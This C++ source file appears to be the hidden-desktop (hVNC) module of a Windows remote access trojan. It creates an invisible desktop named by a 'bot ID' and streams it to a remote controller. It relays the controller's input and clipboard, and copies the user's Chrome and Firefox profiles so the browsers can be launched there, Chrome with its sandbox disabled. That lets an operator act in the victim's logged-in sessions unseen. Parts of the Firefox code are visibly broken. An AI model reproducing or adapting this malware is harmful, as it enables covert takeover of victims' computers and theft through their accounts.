#include "pch.h"
#include "ScreenHideManager.h"
#include <Shlwapi.h>
#include <ShlObj.h>
#include <Tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "Shlwapi.lib")

static HDESK			g_hDesk;
static TCHAR			g_desktopName[MAX_PATH];

ULONG PseudoRand(ULONG* seed)
{
	return (*seed = 1352459 * (*seed) + 2529004207);
}
void GetBotId(TCHAR* botId)
{
	TCHAR windowsDirectory[MAX_PATH];
	TCHAR volumeName[8] = { 0 };
	DWORD seed = 0;

	if (GetWindowsDirectory(windowsDirectory, sizeof(windowsDirectory)))
		windowsDirectory[0] = _T('C');

	volumeName[0] = windowsDirectory[0];
	volumeName[1] = _T(':');
	volumeName[2] = _T('\\');
	volumeName[3] = _T('\0');

	GetVolumeInformation(volumeName, NULL, 0, &seed, 0, NULL, NULL, 0);

	GUID guid;
	guid.Data1 = PseudoRand(&seed);

	guid.Data2 = (USHORT)PseudoRand(&seed);
	guid.Data3 = (USHORT)PseudoRand(&seed);
	for (int i = 0; i < 8; i++)
		guid.Data4[i] = (UCHAR)PseudoRand(&seed);
	wsprintf(botId, _T("%08lX%04lX%lu"), guid.Data1, guid.Data3, *(ULONG*)&guid.Data4[2]);
}
void CopyDir(TCHAR* from, TCHAR* to)
{
	TCHAR fromWildCard[MAX_PATH] = { 0 };
	lstrcpy(fromWildCard, from);
	lstrcat(fromWildCard, _T("\\*"));

	if (!CreateDirectory(to, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
		return;
	WIN32_FIND_DATA findData;
	HANDLE hFindFile = FindFirstFile(fromWildCard, &findData);
	if (hFindFile == INVALID_HANDLE_VALUE)
		return;

	do
	{
		TCHAR currFileFrom[MAX_PATH] = { 0 };
		lstrcpy(currFileFrom, from);
		lstrcat(currFileFrom, _T("\\"));
		lstrcat(currFileFrom, findData.cFileName);

		TCHAR currFileTo[MAX_PATH] = { 0 };
		lstrcpy(currFileTo, to);
		lstrcat(currFileTo, _T("\\"));
		lstrcat(currFileTo, findData.cFileName);

		if
			(
				findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY &&
				_tcscmp(findData.cFileName, _T(".")) &&
				_tcscmp(findData.cFileName, _T(".."))
				)
		{
			if (CreateDirectory(currFileTo, NULL) || GetLastError() == ERROR_ALREADY_EXISTS)
				CopyDir(currFileFrom, currFileTo);
		}
		else
			CopyFile(currFileFrom, currFileTo, FALSE);
	} while (FindNextFile(hFindFile, &findData));
}

CScreenHideManager::CScreenHideManager(CClientSocket* pClient) :CManager(pClient)
{
	m_biBitCount = 32;
	m_bIsWorking = true;
	m_bIsCaptureLayer = false;
	m_oldwidth = ::GetSystemMetrics(SM_CXVIRTUALSCREEN);
	m_oldheigh = ::GetSystemMetrics(SM_CYVIRTUALSCREEN);
	m_hWorkThread = (HANDLE)MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)WorkThread, this, 0, NULL);
	m_hBlankThread = (HANDLE)MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)ControlThread, this, 0, NULL);
}

CScreenHideManager::~CScreenHideManager()
{
	m_oldwidth = 0;
	m_oldheigh = 0;
	WaitForSingleObject(m_hWorkThread, INFINITE);
	WaitForSingleObject(m_hBlankThread, INFINITE);
	CloseHandle(m_hWorkThread);
	CloseHandle(m_hBlankThread);
	SAFE_DELETE(m_pScreenSpy);
}

void CScreenHideManager::ResetScreen(int biBitCount)
{
	InterlockedExchange((LPLONG)&m_bIsWorking, FALSE);
	WaitForSingleObject(m_hWorkThread, INFINITE);
	CloseHandle(m_hWorkThread);
	SAFE_DELETE(m_pScreenSpy);
	m_biBitCount = 32;
	m_hWorkThread = (HANDLE)MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)WorkThread, this, 0, NULL);
}

void CScreenHideManager::MyCreateProcess(char* path, char* command)
{
	STARTUPINFO startupInfo = { 0 };
	startupInfo.cb = sizeof(startupInfo);
	startupInfo.lpDesktop = g_desktopName;
	PROCESS_INFORMATION processInfo = { 0 };
	CreateProcess(path, command, NULL, NULL, FALSE, 0, NULL, NULL, &startupInfo, &processInfo);
}

void CScreenHideManager::OnReceive(LPBYTE lpBuffer, UINT nSize)
{

	switch (lpBuffer[0])
	{
	case COMMAND_FLUSH_HIDE:			//刷新
		ResetScreen(32);
		break;
	case COMMAND_SCREEN_CONTROL_HIDE:	//控制
		ProcessCommand(lpBuffer + 1, nSize - 1);
	break;
	case COMMAND_NEXT_HIDE:				//打开
		NotifyDialogIsOpen();
		break;
	case COMMAND_SCREEN_RESET_HIDE:
		ResetScreen(*(LPBYTE)&lpBuffer[1]);
		break;
	case COMMAND_SCREEN_CTRL_ALT_DEL_HIDE:		//发送快捷键
		m_pScreenSpy->SimulateCtrlAltDel();
		break;
	case COMMAND_SCREEN_GET_CLIPBOARD_HIDE:
		SendLocalClipboard();
		break;
	case COMMAND_SCREEN_SET_CLIPBOARD_HIDE:
		UpdateLocalClipboard((char*)lpBuffer + 1, nSize - 1);
		break;
	case COMMAND_HIDE_USER:
	{
		switch (lpBuffer[1])
		{
			case 0:						//打开桌面
			{
				const DWORD neverCombine = 2;
				const TCHAR* valueName = _T("TaskbarGlomLevel");

				HKEY hKey;
				RegOpenKeyEx(HKEY_CURRENT_USER, _T("Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced"), 0, KEY_ALL_ACCESS, &hKey);
			
				DWORD value;
				DWORD size = sizeof(DWORD);
				DWORD type = REG_DWORD;
				RegQueryValueEx(hKey, valueName, 0, &type, (BYTE*)&value, &size);

				if (value != neverCombine)
					RegSetValueEx(hKey, valueName, 0, REG_DWORD, (BYTE*)&neverCombine, size);
				

				TCHAR explorerPath[MAX_PATH] = { 0 };
				GetWindowsDirectory(explorerPath, MAX_PATH);
				lstrcat(explorerPath, _T("\\"));
				lstrcat(explorerPath, _T("explorer.exe"));


				MyCreateProcess(explorerPath,0);

				APPBARDATA appbarData;
				appbarData.cbSize = sizeof(appbarData);
				for (int i = 0; i < 5; ++i)
				{
					Sleep(1000);
					appbarData.hWnd = FindWindow(_T("shell_TrayWnd"), NULL);
					if (appbarData.hWnd)
						break;
				}

				appbarData.lParam = ABS_ALWAYSONTOP;
				SHAppBarMessage(ABM_SETSTATE, &appbarData);

				RegSetValueEx(hKey, valueName, 0, REG_DWORD, (BYTE*)&value, size);
				RegCloseKey(hKey);
			}
			break;
			case 1:						//cmd
			{
				TCHAR rundllPath[MAX_PATH] = { 0 };
				SHGetFolderPath(NULL, CSIDL_SYSTEM, NULL, 0, rundllPath);
				lstrcat(rundllPath, _T("\\rundll32.exe shell32.dll,#61"));
				MyCreateProcess(0,rundllPath);
			}
			break;
			case 2:						//powershell
			{
				TCHAR path[MAX_PATH] = { 0 };
				lstrcat(path, _T("cmd.exe /c start powershell -noexit -command \"[console]::windowwidth = 100;[console]::windowheight = 30; [console]::bufferwidth = [console]::windowwidth\""));
				MyCreateProcess(0,path);
			}
			break;
			case 3:				//谷歌
			{
				TCHAR chromePath[MAX_PATH] = { 0 };
				SHGetFolderPath(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, chromePath);
				lstrcat(chromePath, _T("\\Google\\Chrome\\"));

				TCHAR dataPath[MAX_PATH] = { 0 };
				lstrcat(dataPath, chromePath);
				lstrcat(dataPath, _T("User Data\\"));

				TCHAR botId[35] = { 0 };
				TCHAR newDataPath[MAX_PATH] = { 0 };
				lstrcat(newDataPath, chromePath);
				GetBotId(botId);
				lstrcat(newDataPath, botId);

				CopyDir(dataPath, newDataPath);

				TCHAR path[MAX_PATH] = { 0 };
				lstrcat(path, _T("cmd.exe /c start "));
				lstrcat(path, _T("chrome.exe"));
				lstrcat(path, _T(" --no-sandbox --allow-no-sandbox-job --disable-3d-apis --disable-gpu --disable-d3d11  --origin-trial-disabled-features=SecurePaymentConfirmation --user-data-dir="));
				lstrcat(path, _T("\""));
				lstrcat(path, newDataPath);

				MyCreateProcess(0, path);
			}
			break;
			case 6:				//火狐
			{
				TCHAR firefoxPath[MAX_PATH] = { 0 };
				SHGetFolderPath(NULL, CSIDL_APPDATA, NULL, 0, firefoxPath);
				lstrcat(firefoxPath, _T("\\Mozilla\\Firefox\\"));

				TCHAR profilesIniPath[MAX_PATH] = { 0 };
				lstrcat(profilesIniPath, firefoxPath);
				lstrcat(profilesIniPath, _T("TaskbarGlomLevel"));

				HANDLE hProfilesIni = CreateFile
				(
					profilesIniPath,
					FILE_READ_ACCESS,
					FILE_SHARE_READ | FILE_SHARE_WRITE,
					NULL,
					OPEN_EXISTING,
					FILE_ATTRIBUTE_NORMAL,
					NULL
				);
				if (hProfilesIni == INVALID_HANDLE_VALUE)
					return;

				DWORD profilesIniSize = GetFileSize(hProfilesIni, 0);
				DWORD read;
				TCHAR* profilesIniContent = new TCHAR[profilesIniSize + 1];
				ReadFile(hProfilesIni, profilesIniContent, profilesIniSize, &read, NULL);
				profilesIniContent[profilesIniSize] = 0;


				TCHAR* isRelativeRead = StrStr(profilesIniContent, _T("IsRelative="));
				if (!isRelativeRead)
				{
					CloseHandle(hProfilesIni);
					SAFE_DELETE(profilesIniContent);
					return;
				}

				isRelativeRead += 11;
				BOOL isRelative = (*isRelativeRead == _T('1'));

				TCHAR* path = StrStr(profilesIniContent, _T("Path="));
				if (!path)
				{
					CloseHandle(hProfilesIni);
					SAFE_DELETE(profilesIniContent);
					return;
				}
				TCHAR* pathEnd = StrStr(path, _T("\r"));
				if (!pathEnd)
				{
					CloseHandle(hProfilesIni);
					SAFE_DELETE(profilesIniContent);
					return;
				}
				*pathEnd = 0;
				path += 5;

				TCHAR realPath[MAX_PATH] = { 0 };
				if (isRelative)
					lstrcpy(realPath, firefoxPath);
				lstrcat(realPath, path);

				TCHAR botId[35];
				GetBotId(botId);

				TCHAR newPath[MAX_PATH];
				lstrcpy(newPath, firefoxPath);
				lstrcpy(newPath, botId);

				CopyDir(realPath, newPath);

				TCHAR browserPath[MAX_PATH] = { 0 };
				lstrcpy(browserPath, _T("cmd.exe /c start "));
				lstrcpy(browserPath, _T("firefox.exe"));
				lstrcpy(browserPath, _T(" -no-remote -profile "));
				lstrcpy(browserPath, _T("\""));
				lstrcpy(browserPath, newPath);
				lstrcpy(browserPath, _T("\""));
				MyCreateProcess(0, browserPath);
			}
			break;
			default:
				break;
		}
	}
	break;
	default:
		break;
	}


}

void CScreenHideManager::sendBITMAPINFO()
{

	DWORD	dwBytesLength = 1 + m_pScreenSpy->getBitmapInfoSize();
	LPBYTE	lpBuffer = new BYTE[dwBytesLength];
	lpBuffer[0] = TOKEN_BITMAPINFO_HIDE;
	memcpy(lpBuffer + 1, m_pScreenSpy->getBitmapInfo(), dwBytesLength - 1);
	Send(lpBuffer, dwBytesLength);
	SAFE_DELETE_AR(lpBuffer);
}

void CScreenHideManager::sendsize()
{
	RECT m_rect;
	m_rect.left = m_pScreenSpy->m_iScreenX;
	m_rect.top = m_pScreenSpy->m_iScreenY;
	m_rect.right = m_pScreenSpy->m_nFullWidth;
	m_rect.bottom = m_pScreenSpy->m_nFullHeight;
	LPBYTE	lpBuffer = new BYTE[sizeof(RECT) + 1];
	lpBuffer[0] = TOKEN_SIZE_HIDE;
	memcpy(lpBuffer + 1, &m_rect, sizeof(RECT));
	Send(lpBuffer, sizeof(RECT) + 1);
	SAFE_DELETE_AR(lpBuffer);
}

void CScreenHideManager::sendFirstScreen()
{
	LPVOID	lpFirstScreen = NULL;
	DWORD	dwBytes;
	lpFirstScreen = m_pScreenSpy->getFirstScreen(&dwBytes);
	if (dwBytes == 0 || !lpFirstScreen)
		return;

	DWORD	dwBytesLength = 1 + dwBytes;
	LPBYTE	lpBuffer = new BYTE[dwBytesLength];
	if (lpBuffer == NULL || dwBytesLength == 0)
		return;

	lpBuffer[0] = TOKEN_FIRSTSCREEN_HIDE;
	memcpy(lpBuffer + 1, lpFirstScreen, dwBytes);

	Send(lpBuffer, dwBytesLength);
	delete[] lpBuffer;
}

void CScreenHideManager::sendNextScreen()
{
	LPVOID	lpNetScreen = NULL;
	DWORD	dwBytes;
	lpNetScreen = m_pScreenSpy->getNextScreen(&dwBytes);
	if (dwBytes == 0 || !lpNetScreen)
		return;
	DWORD	dwBytesLength = 1 + dwBytes;
	LPBYTE	lpBuffer = new BYTE[dwBytesLength];
	if (!lpBuffer)
		return;
	lpBuffer[0] = TOKEN_NEXTSCREEN_HIDE;
	memcpy(lpBuffer + 1, (const char*)lpNetScreen, dwBytes);
	Send(lpBuffer, dwBytesLength);
	SAFE_DELETE_AR(lpBuffer);
}

unsigned CScreenHideManager::WorkThread(LPVOID lparam)
{
	memset(g_desktopName, 0, sizeof(g_desktopName));
	GetBotId(g_desktopName);
	g_hDesk = OpenDesktop(g_desktopName, 0, TRUE, GENERIC_ALL);
	if (!g_hDesk)
		g_hDesk = CreateDesktop(g_desktopName, NULL, NULL, 0, GENERIC_ALL, NULL);
	SetThreadDesktop(g_hDesk);
	CScreenHideManager* pThis = (CScreenHideManager*)lparam;
	pThis->m_pScreenSpy = new CScreenSpy(g_hDesk);
	pThis->sendBITMAPINFO();
	// 等控制端对话框打开
	if (pThis->m_bIsWorking) 	pThis->WaitForDialogOpen();
	pThis->sendsize();
	pThis->sendFirstScreen();
	pThis->m_bIsWorking = true;
	while (pThis->m_bIsWorking)
	{
		pThis->sendNextScreen();
	}

	return 0;
}

// 创建这个线程主要是为了保持一直黑屏
unsigned CScreenHideManager::ControlThread(LPVOID lparam)
{
	static	bool bIsScreenBlanked = false;
	CScreenHideManager* pThis = (CScreenHideManager*)lparam;
	pThis->WaitForDialogOpen();
	while (pThis->IsConnect())
	{
		if (bIsScreenBlanked)
		{
			SystemParametersInfo(SPI_SETPOWEROFFACTIVE, 0, NULL, 0);
			PostMessage(HWND_BROADCAST, WM_SYSCOMMAND, SC_MONITORPOWER, (LPARAM)-1);
			bIsScreenBlanked = false;
		}

		if (pThis->IsMetricsChange() && pThis->m_bIsWorking)
		{
			pThis->ResetScreen(pThis->GetCurrentPixelBits());
			Sleep(2000);
		}
		Sleep(10);
	}
	BlockInput(false);

	return -1;
}

#if !defined(GET_WHEEL_DELTA_WPARAM)
#define GET_WHEEL_DELTA_WPARAM(wParam) ((short)HIWORD(wParam))
#endif
#include <WindowsX.h>
void CScreenHideManager::ProcessCommand(LPBYTE lpBuffer, UINT nSize)
{


	if (nSize % sizeof(MSG) != 0)
		return;

	HWND  hWnd;
	BOOL  mouseMsg = FALSE;
	POINT lastPointCopy;
	SetThreadDesktop(g_hDesk);
	int	nCount = nSize / sizeof(MSG);

	for (int i = 0; i < nCount; i++)
	{
		MSG	*pMsg = (MSG *)(lpBuffer + i * sizeof(MSG));
		switch (pMsg->message)
		{
		case WM_KEYUP:
		case WM_CHAR:
		case WM_KEYDOWN:
		{
			point = lastPoint;
			hWnd = WindowFromPoint(point);
			break;
		}
		default:

		{
			mouseMsg = TRUE;
			point.x = GET_X_LPARAM(pMsg->lParam);
			point.y = GET_Y_LPARAM(pMsg->lParam);

			lastPointCopy = lastPoint;
			lastPoint = point;
			hWnd = WindowFromPoint(point);
			if (pMsg->message == WM_LBUTTONUP)
			{
				lmouseDown = FALSE;
				LRESULT lResult = SendMessageA(hWnd, WM_NCHITTEST, NULL, pMsg->lParam);

				switch (lResult)
				{
				case HTTRANSPARENT:
				{
					SetWindowLongA(hWnd, GWL_STYLE, GetWindowLongA(hWnd, GWL_STYLE) | WS_DISABLED);
					lResult = SendMessageA(hWnd, WM_NCHITTEST, NULL, pMsg->lParam);
					break;
				}
				case HTCLOSE:
				{
					PostMessageA(hWnd, WM_CLOSE, 0, 0);
					break;
				}
				case HTMINBUTTON:
				{
					PostMessageA(hWnd, WM_SYSCOMMAND, SC_MINIMIZE, 0);
					break;
				}
				case HTMAXBUTTON:
				{
					WINDOWPLACEMENT windowPlacement;
					windowPlacement.length = sizeof(windowPlacement);
					GetWindowPlacement(hWnd, &windowPlacement);
					if (windowPlacement.flags & SW_SHOWMAXIMIZED)
						PostMessageA(hWnd, WM_SYSCOMMAND, SC_RESTORE, 0);
					else
						PostMessageA(hWnd, WM_SYSCOMMAND, SC_MAXIMIZE, 0);
					break;
				}
				}
			}
			else if (pMsg->message == WM_LBUTTONDOWN)
			{
				lmouseDown = TRUE;
				hResMoveWindow = NULL;

				RECT startButtonRect;
				HWND hStartButton = FindWindowA((PCHAR)"Button", NULL);
				GetWindowRect(hStartButton, &startButtonRect);
				if (PtInRect(&startButtonRect, point))
				{
					PostMessageA(hStartButton, BM_CLICK, 0, 0);
					continue;
				}
				else
				{
					char windowClass[MAX_PATH] = { 0 };
					RealGetWindowClassA(hWnd, windowClass, MAX_PATH);

					if (!lstrcmpA(windowClass, "#32768"))
					{
						HMENU hMenu = (HMENU)SendMessageA(hWnd, MN_GETHMENU, 0, 0);
						int itemPos = MenuItemFromPoint(NULL, hMenu, point);
						int itemId = GetMenuItemID(hMenu, itemPos);
						PostMessageA(hWnd, 0x1e5, itemPos, 0);
						PostMessageA(hWnd, WM_KEYDOWN, VK_RETURN, 0);
						continue;
					}
				}
			}
			else if (pMsg->message == WM_MOUSEMOVE)
			{
				if (!lmouseDown)
					continue;

				if (!hResMoveWindow)
					resMoveType = SendMessageA(hWnd, WM_NCHITTEST, NULL, pMsg->lParam);
				else
					hWnd = hResMoveWindow;

				int moveX = lastPointCopy.x - point.x;
				int moveY = lastPointCopy.y - point.y;

				RECT rect;
				GetWindowRect(hWnd, &rect);

				int x = rect.left;
				int y = rect.top;
				int width = rect.right - rect.left;
				int height = rect.bottom - rect.top;
				switch (resMoveType)
				{
				case HTCAPTION:
				{
					x -= moveX;
					y -= moveY;
					break;
				}
				case HTTOP:
				{
					y -= moveY;
					height += moveY;
					break;
				}
				case HTBOTTOM:
				{
					height -= moveY;
					break;
				}
				case HTLEFT:
				{
					x -= moveX;
					width += moveX;
					break;
				}
				case HTRIGHT:
				{
					width -= moveX;
					break;
				}
				case HTTOPLEFT:
				{
					y -= moveY;
					height += moveY;
					x -= moveX;
					width += moveX;
					break;
				}
				case HTTOPRIGHT:
				{
					y -= moveY;
					height += moveY;
					width -= moveX;
					break;
				}
				case HTBOTTOMLEFT:
				{
					height -= moveY;
					x -= moveX;
					width += moveX;
					break;
				}
				case HTBOTTOMRIGHT:
				{
					height -= moveY;
					width -= moveX;
					break;
				}
				default:
					continue;
				}
				MoveWindow(hWnd, x, y, width, height, FALSE);
				hResMoveWindow = hWnd;
				continue;
			}
			break;
		}
		}
		for (HWND currHwnd = hWnd;;)
		{
			hWnd = currHwnd;
			ScreenToClient(currHwnd, &point);
			currHwnd = ChildWindowFromPoint(currHwnd, point);
			if (!currHwnd || currHwnd == hWnd)
				break;
		}
		if (mouseMsg)
			pMsg->lParam = MAKELPARAM(point.x, point.y);

		PostMessage(hWnd, pMsg->message,(WPARAM)pMsg->wParam, pMsg->lParam);
	}
}

void CScreenHideManager::UpdateLocalClipboard(char* buf, int len)
{
	if (!::OpenClipboard(NULL))
		return;

	::EmptyClipboard();
	HGLOBAL hglbCopy = GlobalAlloc(GMEM_DDESHARE, len);
	if (hglbCopy != NULL) {
		// Lock the handle and copy the text to the buffer.  
		LPTSTR lptstrCopy = (LPTSTR)GlobalLock(hglbCopy);
		memcpy(lptstrCopy, buf, len);
		GlobalUnlock(hglbCopy);          // Place the handle on the clipboard.  
		SetClipboardData(CF_TEXT, hglbCopy);
		GlobalFree(hglbCopy);
	}
	CloseClipboard();
}

void CScreenHideManager::SendLocalClipboard()
{
	if (!::OpenClipboard(NULL))
		return;
	HGLOBAL hglb = GetClipboardData(CF_TEXT);
	if (hglb == NULL)
	{
		::CloseClipboard();
		return;
	}
	int	nPacketLen = int(GlobalSize(hglb)) + 1;
	LPSTR lpstr = (LPSTR)GlobalLock(hglb);
	LPBYTE	lpData = new BYTE[nPacketLen];
	lpData[0] = TOKEN_CLIPBOARD_TEXT_HIDE;
	memcpy(lpData + 1, lpstr, nPacketLen - 1);
	::GlobalUnlock(hglb);
	::CloseClipboard();
	Send(lpData, nPacketLen);
	delete[] lpData;
}

// 屏幕分辨率是否发生改变
bool CScreenHideManager::IsMetricsChange()
{
	if ((m_oldwidth != ::GetSystemMetrics(SM_CXVIRTUALSCREEN)) || (m_oldheigh != ::GetSystemMetrics(SM_CYVIRTUALSCREEN)))
	{
		if (m_oldwidth == 0 || m_oldheigh == 0)
		{
			return false;
		}
		m_oldwidth = ::GetSystemMetrics(SM_CXVIRTUALSCREEN);
		m_oldheigh = ::GetSystemMetrics(SM_CYVIRTUALSCREEN);
		return true;
	}

	return false;
}

bool CScreenHideManager::IsConnect()
{
	return (m_pClient->IsRunning()) ? true : false;
}

int CScreenHideManager::GetCurrentPixelBits()
{
	return m_biBitCount;
}
